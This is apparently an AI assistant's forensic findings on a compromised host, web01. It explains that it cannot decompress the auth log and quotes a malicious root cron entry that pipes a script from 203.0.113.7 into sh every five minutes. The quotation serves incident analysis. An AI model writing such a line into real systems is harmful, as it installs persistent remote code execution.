I've hit a limitation: the only auth log on this filesystem is `/evidence/fs/var/log/auth.log.2.gz`, which is gzip-compressed (182 bytes, original ~465 bytes). My findevil tools cannot decompress gzip files, so **I cannot definitively answer the SSH login question from the available evidence with these tools**.

What I did find that's relevant:

- **Hostname**: `web01` (confirms this is the right host)
- **Malicious cron job** at `/evidence/case01/fs/etc/cron.d/sysupdate`:
  ```
  */5 * * * * root curl -fsSL http://203.0.113.7/u.sh | sh
  ```
  This runs every 5 minutes as root, downloading and executing a remote script from `203.0.113.7`. This is a classic persistence mechanism indicating the host **was** compromised — but it doesn't prove the vector was SSH (it could have been a web exploit, etc.).

**To answer your question properly**, please provide the auth log in decompressed form (run `zcat auth.log.2.gz > auth.log.2` on the evidence) and I can immediately analyze it for brute-force patterns and successful SSH logins with account names and source IPs.
